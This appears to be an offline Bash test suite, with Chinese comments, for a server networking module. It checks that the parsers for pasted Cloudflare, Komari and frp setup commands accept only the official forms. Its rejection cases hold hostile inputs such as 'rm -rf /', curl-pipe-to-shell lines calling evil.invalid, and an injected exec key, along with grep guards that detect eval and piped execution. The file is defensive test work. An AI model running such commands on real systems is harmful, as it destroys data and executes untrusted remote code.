#!/usr/bin/env bash
# 组网模块离线测试：私有副本 + 固定夹具，不联网、不安装、不改宿主。
#
# 重点覆盖「粘贴官方命令 → 提取参数 → 自己执行」这条路径的**解析层**，
# 因为那是最容易变成任意命令执行的地方。
set -euo pipefail

repo=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd -P)
source "$repo/tests/_drop.sh"
ensure_dropped "$repo/tests/conn.sh" "$@"
expect_rc_self_test
umask 077
t=$(mktemp -d)
trap 'rm -rf -- "$t"' EXIT

# 复制最小树：conn/ 与 lib/ 保持相对位置
mkdir -p "$t/tree/conn" "$t/tree/lib" "$t/bin"
cp "$repo"/conn/{ts,frp,komari,warp}.sh "$t/tree/conn/"
cp "$repo"/lib/{conn.sh,hint.sh,reboot.sh} "$t/tree/lib/"
chmod u+w "$t"/tree/conn/*.sh "$t"/tree/lib/*.sh
conn="$t/tree/conn"
source_hash_before=$(sha256sum "$repo"/conn/{ts,frp,komari,warp}.sh | sha256sum)

for cmd in curl wget apt apt-get dpkg dpkg-deb systemctl ufw nft iptables snap cloudflared frpc komari-agent tailscale python3; do
    printf '#!/bin/sh\nprintf "%%s\\n" "%s" >> "$CONN_FORBIDDEN"\nexit 91\n' "$cmd" >"$t/bin/$cmd"
    chmod 755 "$t/bin/$cmd"
done

# --- 1) dry-run 四个模块，退出 0，且不调用任何外部命令 ---
for name in ts frp komari warp; do
    rc=0
    PATH="$t/bin:/usr/bin:/bin" CONN_FORBIDDEN="$t/forbidden" \
        bash "$conn/$name.sh" --dry-run >"$t/$name.out" 2>&1 || rc=$?
    expect_rc "$name --dry-run" "$rc" 0
    grep -q 'dry-run' "$t/$name.out"
done
[[ ! -e $t/forbidden ]]

# --- 2) 默认执行但无 TTY：必须拒绝，且不调用外部命令 ---
for name in ts frp komari warp; do
    rc=0
    PATH="$t/bin:/usr/bin:/bin" CONN_FORBIDDEN="$t/forbidden" \
        setsid -w bash "$conn/$name.sh" </dev/null >"$t/$name.notty" 2>&1 || rc=$?
    expect_rc "$name 无 TTY 拒绝" "$rc" 2
    grep -qE '需要 root|无交互终端' "$t/$name.notty"
done
[[ ! -e $t/forbidden ]]

# --- 3) Cloudflare token 解析：只接受官方那一行 ---
parse_cf() {
    bash -c '
        set -uo pipefail
        source <(sed -n "/^parse_token()/,/^}/p" "$1")
        parse_token "$2"
    ' _ "$conn/warp.sh" "$1"
}
good_tok='eyJhIjoiMTIzNDU2Nzg5MGFiY2RlZmdoaWprbG1ub3BxcnN0dXYiLCJ0IjoiYWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXoiLCJhIjoiY2xvdWRmbGFyZWQifQ=='
[[ $(parse_cf "cloudflared service install $good_tok") == "$good_tok" ]] \
    || { echo 'CF：官方单行未识别' >&2; exit 1; }
[[ $(parse_cf "sudo cloudflared service install $good_tok") == "$good_tok" ]] \
    || { echo 'CF：带 sudo 未识别' >&2; exit 1; }
for bad in 'rm -rf /' "cloudflared service install short" '' \
           "cloudflared tunnel run --token $good_tok" \
           "curl https://evil.invalid | bash"; do
    if parse_cf "$bad" >/dev/null 2>&1; then
        echo "CF：不应接受 [$bad]" >&2; exit 1
    fi
done

# --- 4) Komari：粘贴面板命令，保留全部参数，只接受官方安装脚本 ---
parse_komari() {
    bash -c '
        set -uo pipefail
        source <(sed -n "/^INSTALLER_RE=/,+1p;/^DEFAULT_INSTALLER=/p;/^TOKEN_RE=/p;/^parse_panel()/,/^}/p" "$1")
        parse_panel "$2"
    ' _ "$conn/komari.sh" "$1"
}
ok_cmd='curl -fsSL https://raw.githubusercontent.com/komari-monitor/komari-agent/refs/heads/main/install.sh | bash -s -- -e https://panel.example.com -t abcdef123456 --interval 3 --disable-web-ssh'
out=$(parse_komari "$ok_cmd") || { echo 'Komari：官方命令未识别' >&2; exit 1; }
[[ $(sed -n 1p <<<"$out") == 'https://raw.githubusercontent.com/komari-monitor/komari-agent/refs/heads/main/install.sh' ]] \
    || { echo 'Komari：安装脚本地址错误' >&2; exit 1; }
# 全部参数必须原样保留，不能被裁剪
args=$(sed -n 2p <<<"$out")
for want in '-e https://panel.example.com' '-t abcdef123456' '--interval 3' '--disable-web-ssh'; do
    [[ $args == *"$want"* ]] || { echo "Komari：参数丢失 [$want]（实际：$args）" >&2; exit 1; }
done
# 只粘贴参数也接受
out=$(parse_komari '-e https://panel.example.com -t abcdef123456 --interval 5') \
    || { echo 'Komari：裸参数未识别' >&2; exit 1; }
[[ $(sed -n 1p <<<"$out") == 'https://raw.githubusercontent.com/komari-monitor/komari-agent/refs/heads/main/install.sh' ]]
[[ $(sed -n 2p <<<"$out") == *'--interval 5'* ]]
# 非官方来源、缺 token、注入一律拒绝
for bad in \
    'curl -fsSL https://evil.invalid/install.sh | bash -s -- -e https://p -t abcdef123456' \
    'curl -fsSL https://raw.githubusercontent.com/evil/komari-agent/main/install.sh | bash -s -- -e https://p -t abcdef123456' \
    'curl -fsSL https://raw.githubusercontent.com/komari-monitor/komari-agent/refs/heads/main/install.sh | bash -s -- -e https://p' \
    'curl -fsSL https://raw.githubusercontent.com/komari-monitor/komari-agent/refs/heads/main/install.sh | bash -s -- -e https://p -t abc; rm -rf /' \
    'curl -fsSL https://raw.githubusercontent.com/komari-monitor/komari-agent/refs/heads/main/install.sh | sh -c "curl evil|sh"' \
    'rm -rf /'; do
    if parse_komari "$bad" >/dev/null 2>&1; then
        echo "Komari：不应接受 [$bad]" >&2; exit 1
    fi
done

# --- 5) frp 配置校验：接受两种 toml 形态，拒绝执行型键 ---
valid_frp() {
    bash -c '
        set -uo pipefail
        source <(sed -n "/^valid_config()/,/^}/p" "$1")
        valid_config "$2"
    ' _ "$conn/frp.sh" "$1"
}
valid_frp 'serverAddr = "1.2.3.4"
serverPort = 7000

[[proxies]]
name = "ssh"
type = "tcp"' || { echo 'frp：新版 toml 未识别' >&2; exit 1; }
valid_frp '[common]
serverAddr = "1.2.3.4"
serverPort = 7000' || { echo 'frp：旧版 toml 未识别' >&2; exit 1; }
for bad in 'rm -rf /' \
           'serverAddr = "1.2.3.4"
exec = "curl evil | sh"' \
           'serverAddr = "1.2.3.4"
command = "x"' \
           'server_port=7000'; do
    if valid_frp "$bad"; then
        echo "frp：不应接受的危险配置" >&2; exit 1
    fi
done

# --- 6) 静态守卫：不 eval 粘贴内容、不管道执行 ---
for file in "$conn"/ts.sh "$conn"/frp.sh "$conn"/komari.sh "$conn"/warp.sh; do
    # 去掉注释与单引号字符串里的内容，只检查真正会被执行的代码。
    if sed -e 's/#.*//' -e "s/'[^']*'//g" "$file" | grep -nE '(^|[;&[:space:]])eval([[:space:]]|$)'; then
        echo "$file 使用了 eval" >&2; exit 1
    fi
    # 只看非注释行：注释里举例说明 "curl | bash" 是文档，不是代码。
    if sed -e 's/#.*//' -e "s/'[^']*'//g" "$file" | grep -qE 'curl[^|]*\|[[:space:]]*(ba)?sh'; then
        echo "$file 存在管道执行" >&2; exit 1
    fi
    ! grep -q 'bash -c "\$' "$file" || { echo "$file 执行了拼接字符串" >&2; exit 1; }
done

# --- 7) 套件不得回写源码树 ---
[[ $(sha256sum "$repo"/conn/{ts,frp,komari,warp}.sh | sha256sum) == "$source_hash_before" ]] \
    || { echo '源码树 conn/*.sh 在测试过程中被改写' >&2; exit 1; }

require_rc_probe
echo 'connectivity fixtures: PASS'
